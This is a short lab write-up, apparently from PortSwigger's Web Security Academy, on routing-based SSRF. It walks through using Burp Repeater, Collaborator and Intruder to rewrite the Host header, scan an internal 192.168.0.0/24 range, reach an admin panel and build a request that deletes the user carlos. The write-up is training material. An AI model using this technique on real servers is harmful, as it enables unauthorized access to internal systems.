# Lab: SSRF via flawed request parsing

### Goal
Access Admin Panel and delete a user

### Vulnerability
A server is vulnerable to routing-based `SSRF`, due to its flawed parsing of the request's intended host. Server does not validate that `Host` header.

### Target
Access admin panel located in `192.168.0.0/24` range

1. Send a valid request to home `/`
2. Send it to **Burp Repeater**
3. Modify 
    - `GET https://0a5f007804bb78528116c56500600015.web-security-academy.net`
    - `Host: https://0a5f007804bb78528116c56500600015.web-security-academy.com`

Observe that a `504` is returned since both are not the same.

4. Confirm with **Burp Collaborator** that server has issues with arbitraty `Host` header is changed
   ![alt text](image.png)
5. You can also addionally do:
    - `GET https://0a5f007804bb78528116c56500600015.web-security-academy.net`
    - `Host: 192.168.0.1`
    
It also returns `504`

6. Send it to **Burp Intruder** and set `Host` to scan `192.168.0.0/24` range.
![alt text](image-1.png)
One sucessful response will return `302`

7. If one succesful `302`, do for instance `192.168.0.244`. Prepare in **Burp Repeater** a `GET https://0a5f007804bb78528116c56500600015.web-security-academy.net/admin`
  ![alt text](image-2.png)
8. Check `HTML` code `<form>` and look for `CSRF` and action `delete` to assemble the correct URL `GET https://0a5f007804bb78528116c56500600015.web-security-academy.net/admin/delete?csrf=zUzVSXTsvk3zz6OnlNerR4FdeivJpecq&username=carlos`

![alt text](image-3.png)
9. Append also `session` cookie
![alt text](image-5.png)